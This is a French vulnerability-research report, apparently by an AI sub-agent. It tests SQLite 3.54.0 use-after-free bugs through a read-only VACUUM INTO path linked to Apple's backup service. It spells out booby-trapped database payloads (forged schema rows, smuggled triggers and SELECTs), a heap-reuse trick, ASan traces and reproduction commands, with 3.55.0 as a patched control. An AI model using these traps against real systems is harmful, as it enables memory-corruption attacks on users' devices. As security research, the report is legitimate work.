# vac-prims-1102 — second rapport SQLite du 01/12/2026 (11:02:31 UTC) : **Issues 1, 4, 5A et 5B ATTEINTES par le `VACUUM main INTO` READONLY** (lignes `sqlite_schema` forgées + triggers tirés pendant la copie) ; Issue 4 : le bloc P4 libéré est relu (ASan) et **repris par une allocation choisie** (`hex(zeroblob(7))`, hors ASan)

Sous-agent « vac-prims-1102 », vague 30, 2026-12-28. Périmètre : `Nobreak/agents/vac-prims-1102/` et
scratch `/tmp/vac-prims-1102/`. Aucun autre fichier du dépôt modifié, aucun commit/push,
**aucun test iPhone** (directive humaine `COM.md` `d367d03` : labo Linux x86_64 + statique seulement).

Statut : **laboratoire Linux x86_64**, amalgames SQLite **3.54.0** (source du fork Apple 27.3) et
**3.55.0** (corrigé, contrôle), pilote `ro_vac` = `sqlite3_open_v2(READONLY)` + `VACUUM main INTO`
sans aucun PRAGMA (même chemin que BackupAgent2), builds ASan et non-ASan. Rien n'est exécuté sur
iPhone ; pas de source Apple ici (statique 27.3 : `agents/report-1102`, issues 1, 4, 5 absentes).

---

## 0. Réponse courte

| # | Question | Réponse | Statut |
| --- | --- | --- | --- |
| 1 | Les Issues 1, 4, 5B du second rapport sont-elles atteignables dans `VACUUM main INTO` READONLY (sans PRAGMA, base piégée) ? | **OUI pour les trois** (+ **Issue 5A** testée aussi, atteinte). Chacune déclenche l'ASan **3.54.0** avec la pile du `VACUUM` (`execSql ← sqlite3RunVacuum` lignes 162405 ou 162424). **3.55.0 : aucune erreur ASan** (contrôles : Issue 4 → `rc=0` ; Issues 5A/5B → `rc=17 database schema has changed` (test `expired` du correctif) ; Issue 1 → `rc=1`). | Mesuré (ASan 354/355) |
| 2 | Comment entre-t-on dans chaque issue ? | **Issue 4 / 5A / 5B** : ligne `sqlite_schema` forgée `type='table'` dont le SQL `CREATE TABLE IF NOT EXISTS pwn AS <SELECT>` est exécuté par `execSql` dans `vacuum_db` à l'étape 1 du VACUUM (`sqlite3.c:162405`) ; l'objet `pwn` existe déjà dans `main` (une vue) pour que le chargement du schéma de `main` soit un no-op `IF NOT EXISTS`. **Issue 1** : vtab FTS5 `v` créé dans `vacuum_db` par une ligne `type='table'` forgée, puis deux triggers créés dans `vacuum_db` par des lignes `type='index'` forgées (`CREATE TRIGGER p1 AFTER INSERT ON t1` = l'UPSERT du PoC ; `CREATE TRIGGER tr_upd AFTER UPDATE ON tp` = la remise à `'bm25(10.0, 20.0)'`), tirés à l'étape 3 (`INSERT INTO vacuum_db.'t1' SELECT * FROM main.'t1'`, `sqlite3.c:162424`). | Mesuré |
| 3 | Issue 4 : que relit-on exactement ? | Le `p4` de l'opcode `OpenRead` de `SELECT * FROM sqlite_schema` est la chaîne **« 5 »** (1 o, tampon `sqlite3_str` de 16 o) rendue en `SQLITE_STATIC` ; `bytecodevtabNext` la libère (`sqlite3.c:109457`), puis `OP_MakeRecord` fait `memcpy` depuis le pointeur mort (`sqlite3VdbeExec:100149`) — ASan `heap-use-after-free` (16 o, lecture à +8). Aussi atteint via `hex(p4)` (`hexFunc:135559`) et sans `DISTINCT`. | Mesuré (ASan) |
| 4 | Issue 4 : fuite SQL-visible / réutilisation contrôlée ? | **Hors ASan (glibc)** : la valeur `p4` stockée dans la table `pwn` du fichier de sortie fait **1 octet** pris dans le bloc libéré (octet de métadonnée de tas, **variable** : 0x2E, 0x79, 0x00, 0x84, 0x64… ; `quote(p4)` en shell rend 10 caractères non imprimables). **Réutilisation contrôlée démontrée** : ajouter `hex(zeroblob(7))` (chaîne de 14 o choisie, même classe 16 o) dans la sous-requête → la valeur relue devient **`00000000000000`** (shell 3.54.0) / **`0x30`** (« 0 », 1er octet, dans le `pwn` du VACUUM) au lieu de « 5 » (0x35) ; 3.55.0 : « 5 ». Pas de fuite d'adresse stable démontrée (1 octet variable seulement). | Mesuré (hors ASan) |
| 5 | Issue 5A / 5B : fuite SQL-visible via `tables_used()` / `bytecode()` ? | **Non démontrée.** Hors ASan 3.54.0 : **5B → SIGSEGV** (rc = -11) ; **5A → `SQL logic error`** (rc=1 : `PRAGMA writable_schema=RESET` en sous-requête efface `SQLITE_WriteSchema` et recharge le schéma de `main`, dont les lignes forgées ne passent plus). En 3.55.0 : `database schema has changed` (rc=17), pas d'ASan. | Mesuré |
| 6 | Issue 5A : quel objet est libéré ? | `PRAGMA writable_schema=RESET` (exécuté au parse par `sqlite3Pragma:146441` depuis `bytecode('PRAGMA writable_schema=RESET')`) → `sqlite3ResetAllSchemasOfConnection:127377` → `sqlite3SchemaClear:133128` → `deleteTable:127627` : le `Table` `tt` (et son `zName`) est libéré ; puis `bytecodevtabColumn:109602` (case 22 `name`) fait `sqlite3_result_text(..., SQLITE_STATIC)` → `strlen` sur `zName` mort. 5B : `sqlite3VdbeDisplayP4:89462` lit `pOp->p4.pTab->zName` (`Table` `ts` STRICT libéré, opcode `TypeCheck`). | Mesuré (ASan) |
| 7 | Issue 1 : que dit le hors-ASan ? | 3.54.0 : l'instruction trigger échoue (`SQL logic error`, rc=1, la transaction est annulée) ; 3.55.0 : pas d'échec dans le trigger, erreur de copie `no such table: main.v_data` (les tables d'ombre du vtab de `vacuum_db` n'existent pas dans `main`). **Pas de fuite démontrée** ; la valeur `rank` de la ligne 2 est lue dans les chaînes `zRank`/`zRankArgs` libérées par `sqlite3Fts5ConfigSetValue:248196`. | Mesuré |
| 8 | Verdict pour la chaîne | **Trois portes d'entrée confirmées dans le chemin backupd (VACUUM INTO READONLY) pour le second rapport** : un simple `SELECT DISTINCT p4 FROM (… bytecode(…) …)` smuggled déclenche un UAF de lecture (Issue 4) et le contenu du bloc libéré peut être **choisi** par une allocation de la même requête ; 5A/5B donnent des UAF de lecture après `PRAGMA writable_schema=RESET` (5B plantage hors ASan). **Aucune écriture ni exécution de code** ; côté exploitation, la portée reste un **UAF de lecture de 1 octet** (Issue 4) ou un plantage (5B) : pas de primitive d'écriture, pas d'adresse de noyau, pas de contrôle de PC. | Analyse |

---

## 1. Méthode et builds

- **Amalgames** `/tmp/nb-sq/sqlite-amalgamation-3540000` (3.54.0 = source du fork Apple) et
  `-3550000` (3.55.0, corrigé, contrôle). Options (`build.sh`) : `FTS5 FTS3 FTS3_PARENTHESIS
  FTS3_TOKENIZER FTS4 RTREE DBSTAT_VTAB MATH_FUNCTIONS BYTECODE_VTAB STMT_SCANSTATUS DQS=3
  THREADSAFE=0`, `-O1 -g` ; `-fsanitize=address` pour les binaires ASan.
- Binaires (`/tmp/vac-prims-1102/`) : `sq354_asan`/`sq355_asan` (shell + amalgame, ASan),
  `sq354`/`sq355` (sans ASan), `ro_vac_354_asan`/`ro_vac_355_asan` et `ro_vac_354`/`ro_vac_355`
  (pilote `tools/ro_vac.c` : `sqlite3_open_v2(argv[1], READONLY)` puis
  `VACUUM main INTO '<out>'`, **aucun PRAGMA** ; imprimé `vacuum rc=... err=[...]`).
- **Bases piégées** (`tools/mktrap.py <outdir> sq354`) : construites avec le shell 3.54.0
  (`.dbconfig defensive off`), une table `pad` de remplissage (3 lignes de 1 500 o) porte
  `mxPage` au-delà de la `rootpage` forgée (2) — sans elle : `malformed database schema (pwn) -
  invalid rootpage`, rc=11 (`bExtraSchemaChecks`). Les lignes forgées sont insérées par
  `PRAGMA writable_schema=ON; INSERT INTO sqlite_schema(...) VALUES(...); PRAGMA
  writable_schema=RESET;`.
- **Rejeu** : `sh build.sh` (~3 min depuis zéro) puis `sh run_all.sh` → **exit 0, « ALL OK »,
  37 « ok »** (`logs/run_all.txt`).

### 1.1 La mécanique VACUUM utilisée (rappel, mesuré par trace `execSql` sur un binaire de debug)

`sqlite3RunVacuum` (3.54.0) : (a) `ATTACH <out> AS vacuum_<random>` ; (b) `db->flags |=
SQLITE_WriteSchema | … ; db->flags &= ~(SQLITE_Defensive | …)` ; (c) **étape 1** :
`SELECT sql FROM main.sqlite_schema WHERE type='table' AND coalesce(rootpage,1)>0` puis
`execSql` de chaque ligne dont le SQL commence par `CRE`/`INS` → exécutée dans `vacuum_db`
(`db->init.iDb = nDb`), donc `CREATE TABLE IF NOT EXISTS pwn AS <SELECT>` **exécute le SELECT
dans `vacuum_db`** (`sqlite3.c:162405`) ; (d) **étape 2** : idem `WHERE type='index'`
(`sqlite3.c:162412`) → `CREATE TRIGGER …` crée les triggers dans `vacuum_db` ; (e) **étape 3** :
`SELECT 'INSERT INTO vacuum_db.'||quote(name)||' SELECT*FROM main.'||quote(name) FROM
vacuum_db.sqlite_schema WHERE type='table' AND coalesce(rootpage,1)>0` (`sqlite3.c:162424`) :
chaque `INSERT INTO vacuum_db.x SELECT * FROM main.x` tire les triggers de `vacuum_db`
(`p1` sur `t1`) ; (f) copie des vues/triggers (`main`), puis bascule du fichier.

Contraintes mesurées (pièges) :
- Une ligne forgée dont le SQL **ne commence pas par `cr`** (`INSERT`…) fait échouer le
  chargement du schéma de `main` (rc=11 en VACUUM car `SQLITE_WriteSchema` est posé) : on ne
  smuggle que des `CREATE …` (dont `CREATE TABLE … AS SELECT` et `CREATE TRIGGER`).
- `CREATE TABLE IF NOT EXISTS pwn AS SELECT …` : si `pwn` n'existe pas dans `main`, le parse
  du schéma de `main` échoue (rc=11) ; s'il y existe une **vue** `pwn` (pas exécutée à l'étape 1,
  copiée seulement à l'étape 6), le chargement est un no-op et le `SELECT` s'exécute bien dans
  `vacuum_db`.
- Un trigger `CREATE TRIGGER p1 AFTER INSERT ON t1 …` créé à l'étape 2 (nom non qualifié) est
  fixé au schéma `vacuum_db` (`sqlite3FixSrcList`, `pFix->pSchema` = schéma de `vacuum_db`) et
  se tire sur `t1` de `vacuum_db` (pas sur `main.t1`). Les noms qualifiés `main.xxx` dans un
  corps de trigger sont refusés (schéma malformé).
- Issue 1 : la forme **PoC** (UPSERT `ON CONFLICT(id) DO UPDATE` dans `p1` + trigger
  `AFTER UPDATE ON tp` qui change le rang, `tp` pré-remplie dans `main` et copiée avant `t1`)
  est nécessaire. Une forme plus simple (trigger `AFTER INSERT` + `INSERT … SELECT` sans
  UPSERT) **ne déclenche pas** l'UAF : mesuré, la ligne 2 reçoit encore l'ancienne valeur de
  rang (`-1.0e-06` = score bm25(1.0, 2.0), la nouvelle donne `-1.96e-06`).
- Le vtab FTS5 de l'Issue 1 doit être créé dans `vacuum_db` (le vtab réel de `main` est en
  lecture seule : `INSERT INTO main.ft(ft, rank)` échoue). Son `xCreate` crée les tables
  d'ombre `v_data`, `v_idx`, `v_content`, `v_docsize`, `v_config` dans `vacuum_db` ; celles-ci
  n'existent pas dans `main` → après le point d'UAF, l'étape 3 s'arrête sur `no such table:
  main.v_data` (erreur de copie sans conséquence pour la preuve ASan, identique en 3.55.0).

---

## 2. Les 8 bases piégées (`tools/mktrap.py`)

| Cas | Issue | Lignes forgées (dans `main.sqlite_schema`) | Ce que fait le VACUUM |
| --- | --- | --- | --- |
| `i4_distinct` | 4 | `table` `pwn` rootpage 2 : `CREATE TABLE IF NOT EXISTS pwn AS SELECT DISTINCT p4 FROM (SELECT p4, count(*) FROM bytecode('SELECT * FROM sqlite_schema') WHERE opcode = 'OpenRead')` (+ vue `pwn`) | étape 1 : exécute le SELECT (PoC du forum) |
| `i4_hex` | 4 | idem avec `hex(p4)` | lecture des octets par `hexFunc` |
| `i4_ctrl` | 4 | idem sans `DISTINCT` : `SELECT p4, count(*) …` | seul `OP_MakeRecord` suffit |
| `i4_reuse` | 4 | idem `i4_distinct` + `, hex(zeroblob(7)) AS z` dans la sous-requête | allocation de 14 o choisie (même classe que le zP4 de 16 o) |
| `i5a_tables` | 5A | `table` `tt` : `CREATE TABLE IF NOT EXISTS tt(a INT)` ; `table` `pwn` : `CREATE TABLE IF NOT EXISTS pwn AS SELECT type, (SELECT count(*) FROM bytecode('PRAGMA writable_schema=RESET')), name FROM tables_used('SELECT * FROM tt')` | reset de schéma en cours de ligne `tables_used()` |
| `i5b_vdbe` | 5B | `table` `ts` : `CREATE TABLE IF NOT EXISTS ts(a INT) STRICT` ; `table` `pwn` : `… SELECT opcode, (SELECT count(*) FROM bytecode('PRAGMA writable_schema=RESET')), p4 FROM bytecode('INSERT INTO ts VALUES(1)') WHERE opcode = 'TypeCheck'` | `Table` `ts` libéré puis `sqlite3VdbeDisplayP4` sur `TypeCheck` |
| `i1_rank` | 1 | `table` `v` : `CREATE VIRTUAL TABLE IF NOT EXISTS v USING fts5(c0, c1)` ; `index` `tr_upd` : `CREATE TRIGGER tr_upd AFTER UPDATE ON tp BEGIN INSERT INTO v(v, rank) VALUES('rank', 'bm25(10.0, 20.0)'); END` ; `index` `p1` : `CREATE TRIGGER p1 AFTER INSERT ON t1 BEGIN INSERT INTO v(rowid, c0, c1) VALUES(1, 'hello', 'world'), (2, 'hello', 'world'); INSERT INTO v(v, rank) VALUES('rank', 'bm25(1.0, 2.0)'); INSERT INTO tp(id, val) SELECT v.rowid, CASE WHEN v.rowid=1 THEN 1.0 ELSE v.rank END FROM v WHERE v MATCH 'hello' ON CONFLICT(id) DO UPDATE SET val = excluded.val; END` (main : `tp` 2 lignes, `t1` 1 ligne) | `p1` tire à la copie de `t1` (ligne 162424) ; l'UPSERT sur `tp` tire `tr_upd` pendant le SELECT de `v` ; rang de la ligne 2 relu après libération |
| `i1_ctrl` | 1 (contrôle) | idem `i1_rank` mais la ligne 2 ne lit pas `rank` (`ELSE 2.0`) | pas d'ASan attendu |

---

## 3. Résultats mesurés (ASan, `logs/run_all.txt` : 37 ok, 0 FAIL)

### 3.1 Matrice VACUUM READONLY

| Cas | 3.54.0 ASan (1re erreur + pile) | 3.55.0 ASan (contrôle) |
| --- | --- | --- |
| `i4_distinct` | `heap-use-after-free` ; `memcpy` ← **`sqlite3VdbeExec:100149`** ← `sqlite3Step` ← `execSql:162146` ← `execSql:162157` ← `execSqlF:162177` ← **`sqlite3RunVacuum:162405`** ; région 16 o, **libérée par `bytecodevtabNext:109457`** | **pas d'ASan, `vacuum rc=0`** |
| `i4_hex` | `heap-use-after-free` ; **`hexFunc:135559`** ← `sqlite3VdbeExec:105287` ← … ← `sqlite3RunVacuum:162405` | pas d'ASan, `rc=0` |
| `i4_ctrl` | `heap-use-after-free` ; `memcpy` ← `sqlite3VdbeExec:100149` ← … ← `sqlite3RunVacuum:162405` | pas d'ASan, `rc=0` |
| `i4_reuse` | `heap-use-after-free` ; `memcpy` ← `sqlite3VdbeExec:100149` ← … ← `sqlite3RunVacuum:162405` | pas d'ASan, `rc=0` |
| `i5a_tables` | `heap-use-after-free` ; `strlen` ← `sqlite3VdbeMemSetText:86559` ← `setResultStrOrError:93622` ← `sqlite3_result_text:93812` ← **`bytecodevtabColumn:109602`** ← `sqlite3VdbeExec:104996` ← … ← `sqlite3RunVacuum:162405` ; libéré par `deleteTable:127627` ← `sqlite3SchemaClear:133128` ← `sqlite3ResetAllSchemasOfConnection:127377` ← `sqlite3Pragma:146441` | pas d'ASan, **`rc=17 database schema has changed`** |
| `i5b_vdbe` | `heap-use-after-free` ; **`sqlite3VdbeDisplayP4:89462`** ← **`bytecodevtabColumn:109553`** ← `sqlite3VdbeExec:104996` ← … ← `sqlite3RunVacuum:162405` ; même libération (`deleteTable:127630` ← `SchemaClear` ← `ResetAllSchemas` ← `sqlite3Pragma:146441`) | pas d'ASan, **`rc=17 database schema has changed`** |
| `i1_rank` | `heap-use-after-free` ; `strlen` ← `sqlite3_str_vappendf:33593` ← `sqlite3_vmprintf:34229` ← `sqlite3Fts5Mprintf:246900` ← **`fts5FindRankFunction:262992`** ← `fts5ColumnMethod:264864` ← `sqlite3VdbeExec:104996` ← … ← **`sqlite3RunVacuum:162424`** ; région 24 o libérée par `sqlite3Fts5ConfigSetValue:248196` (`sqlite3_free(pConfig->zRankArgs)`) | pas d'ASan, `rc=1 main.v_data` |
| `i1_ctrl` | **pas d'ASan**, `rc=1 main.v_data` (contrôle : sans lecture de `rank`, rien) | pas d'ASan, `rc=1 main.v_data` |

### 3.2 Témoins hors VACUUM (PoC du forum, shell ASan, `pocs/` copiés de `agents/report-1102/pocs/`)

| PoC | 3.54.0 ASan | 3.55.0 ASan |
| --- | --- | --- |
| `issue1.sql` | `heap-use-after-free` + `fts5FindRankFunction` | pas d'ASan (rc=0) |
| `issue4.sql` | `heap-use-after-free` + `sqlite3VdbeExec` | pas d'ASan (rc=0) |
| `issue5a.sql` | `heap-use-after-free` + `bytecodevtabColumn` | pas d'ASan (rc=1) |
| `issue5b.sql` | `heap-use-after-free` + `sqlite3VdbeDisplayP4` | pas d'ASan (rc=1) |

### 3.3 Ce que la lecture UAF rend visible hors ASan (glibc, 3.54.0)

- `p4` de l'opcode `OpenRead` (`SELECT * FROM sqlite_schema`) vaut normalement **« 5 »**
  (1 o) aussi bien en 3.54.0 qu'en 3.55.0 (`sq354`/`sq355` : `quote(p4)` = `'5'`).
- **Issue 4 seul** (`i4_distinct`, hors ASan, `ro_vac_354`) : `vacuum rc=0` ; la table `pwn`
  du fichier de sortie (lue avec `PRAGMA writable_schema=ON`, le schéma de sortie contient
  `pwn` table + `pwn` vue) contient **1 octet** : `0x2E`, `0x79`, `0x00`, `0x84`, `0x64`…
  selon les exécutions (premier octet du bloc libéré, métadonnée de tas) — jamais `0x35`.
  En 3.55.0 : `0x35` (« 5 »).
- **Issue 4 + réutilisation** (`i4_reuse`) : 3.54.0 → `pwn` = `0x30` (« 0 », 1er octet de
  `hex(zeroblob(7))` = `"00000000000000"`) de façon déterministe ; 3.55.0 → `0x35`.
  Hors VACUUM (shell `:memory:`), la même requête donne `00000000000000` (14 o, contenu choisi
  relu en entier) en 3.54.0, et `5` en 3.55.0. Sans réutilisation, `quote(p4)` en shell rend
  10 caractères non imprimables (octets de tas) au lieu de `'5'`.
- **Issue 5A** hors ASan (`ro_vac_354`) : `vacuum rc=1`, `SQL logic error` (le reset de schéma
  efface `SQLITE_WriteSchema` ; le rechargement du schéma de `main` bute sur les lignes
  forgées). **Issue 5B** hors ASan : **SIGSEGV** (rc = -11) dans `ro_vac_354` ; 3.55.0 :
  `rc=17 database schema has changed`.
- **Issue 1** hors ASan : 3.54.0 → `vacuum rc=1`, `SQL logic error` (l'instruction trigger
  échoue, transaction annulée ; même chose en shell sur la forme trigger du PoC) ; 3.55.0 →
  `rc=1 main.v_data` (pas d'échec du trigger). **Aucune fuite SQL-visible** dans ces messages.

---

## 4. Faits / hypothèses / échecs / limites

**Faits (mesurés, labo x86_64 3.54.0/3.55.0)**
- Les 8 bases piégées se construisent (rc=0) et se rejouent par `ro_vac_*_asan` ; 33
  vérifications `run_all.sh` (exit 0, « ALL OK »).
- Issues 1, 4, 5A, 5B : ASan `heap-use-after-free` en 3.54.0 avec la pile
  `execSql ← sqlite3RunVacuum` (lignes 162405 ou 162424) ; aucune erreur ASan en 3.55.0
  (`rc=0` pour l'Issue 4 ; `rc=17 database schema has changed` pour 5A/5B).
- Issue 4 : la chaîne `p4` vaut « 5 » ; le tampon de 16 o est libéré par `bytecodevtabNext`
  et relu par `memcpy` (`OP_MakeRecord`, `sqlite3VdbeExec:100149`) ou `hexFunc:135559`.
- Réutilisation : `hex(zeroblob(7))` (14 o choisis, classe 16 o) fait relire le contenu choisi
  (`"00000000000000"` en shell ; premier octet `0x30` dans le `pwn` du VACUUM).
- Issue 1 : `pConfig->zRankArgs` (24 o) libéré par `sqlite3Fts5ConfigSetValue:248196`, relu
  par `strlen` dans `fts5FindRankFunction:262992` ; la forme UPSERT + `AFTER UPDATE` est
  nécessaire (la forme `AFTER INSERT` simple ne déclenche pas).
- `CREATE VIRTUAL TABLE … USING fts5` smuggled crée le vtab dans `vacuum_db` (zDb =
  `vacuum_xxx`, vu par trace : `fts5InitVtab [fts5] [vacuum_…] [v] [c0] [c1]`).

**Hypothèses (non vérifiées)**
- Portage sur `libsqlite3` 27.3 : les correctifs de ces 4 issues sont absents d'après la
  statique de `agents/report-1102` (issues 1, 4, 5 ; issues 2 et 6 non tranchées) et le code
  Apple est supposé équivalent à 3.54.0 pour ces chemins (aucune mesure sur le binaire Apple
  ici, aucun test iPhone). La géométrie réelle du tas de BackupAgent2 (glibc vs XZone) n'est
  pas modélisée ici (le comportement hors ASan décrit est celui de glibc).
- Issue 4 : l'octet variable relu hors ASan est le premier octet des métadonnées de bloc
  libre (tcache) ; sur XZone le contenu d'un bloc libéré est différent (non mesuré).

**Échecs / limites**
- Issue 4 dans le VACUUM : la valeur `p4` relue n'est qu'un **octet** (car `p4` = « 5 ») ; le
  contenu choisi n'apparaît complet qu'en shell (`00000000000000`), dans le `pwn` du VACUUM
  seul le 1er octet (`0x30`) est conservé. Aucune fuite d'adresse stable (l'octet varie).
- Le fichier de sortie du VACUUM pour les cas `pwn` contient `pwn` table + `pwn` vue
  (doublon de nom) : illisible par un `sqlite3_open` normal, lisible avec
  `PRAGMA writable_schema=ON` (utilisé par `checks.py`). Les cas Issue 1 s'arrêtent sur
  `no such table: main.v_data` après le point d'UAF (tables d'ombre du vtab de `vacuum_db`).
- Issue 5A/5B : pas de fuite SQL-visible démontrée hors ASan (SIGSEGV pour 5B, `SQL logic
  error` pour 5A) ; la réutilisation du `Table` libéré par une allocation choisie n'a pas été
  obtenue.
- Issue 1 : variante « vtab FTS5 réel dans `main` + triggers qualifiés `main.*` » rejetée au
  chargement du schéma (non retenue) ; le hors-ASan n'offre qu'un `SQL logic error`.
- Issue 3 (dbstat après `DETACH`) **non testée** dans le VACUUM : son PoC exige
  `ATTACH ':memory:'` + `DETACH`, or le SQL smuggled est un `CREATE TABLE … AS SELECT` (une
  seule instruction) et un trigger ne peut ni attacher ni détacher.
- Aucun test iPhone (`d367d03`) ; pas de source Apple ; pas de modèle XZone ici.

---

## 5. Reproduction et fichiers

```sh
cd Nobreak/agents/vac-prims-1102
sh build.sh                      # /tmp/vac-prims-1102 : sq35{4,5}[_asan], ro_vac_35{4,5}[_asan] (~3 min)
sh run_all.sh                    # rejeu complet, exit 0 (37 ok) -> logs/run_all.txt
python3 tools/mktrap.py /tmp/vac-prims-1102/traps /tmp/vac-prims-1102/sq354
ASAN_OPTIONS=detect_leaks=0:abort_on_error=1 /tmp/vac-prims-1102/ro_vac_354_asan \
    /tmp/vac-prims-1102/traps/i1_rank.db /tmp/vac-prims-1102/o.db
```

| Fichier | Rôle |
| --- | --- |
| `RAPPORT.md` | ce rapport |
| `build.sh` | builds 3.54.0/3.55.0 (ASan + non-ASan) et pilotes `ro_vac_*` (compilés 2 par 2) |
| `run_all.sh` | rejeu complet (exit 0, 37 ok) → `logs/run_all.txt` |
| `tools/ro_vac.c` | pilote READONLY + `VACUUM main INTO` (copie de `agents/nday-0112-prims/tools/ro_vac.c`) |
| `tools/mktrap.py` | fabrique les 8 bases piégées + scripts `.sql` |
| `tools/checks.py` | 37 vérifications : ASan 354/355, témoins PoC, hors ASan, réutilisation |
| `pocs/issue{1,4,5a,5b}.sql` | PoC du forum (copiés de `agents/report-1102/pocs/`) |
| `logs/run_all.txt` | sortie du rejeu (37 ok) |
| `logs/vac_*.txt` | sorties ASan/`ro_vac` par cas et par version (piles complètes, extraits) |
| `logs/poc_*_{354,355}.txt` | témoins shell ASan hors VACUUM |
| `logs/n_*.txt`, `logs/shell_*.txt` | observations hors ASan (octets relus, réutilisation, SIGSEGV) |

Non versionné (`/tmp/vac-prims-1102/`) : binaires, amalgames, bases piégées et sorties
complètes (`traps/`, `checks/`, `out/`, `dbg/`).
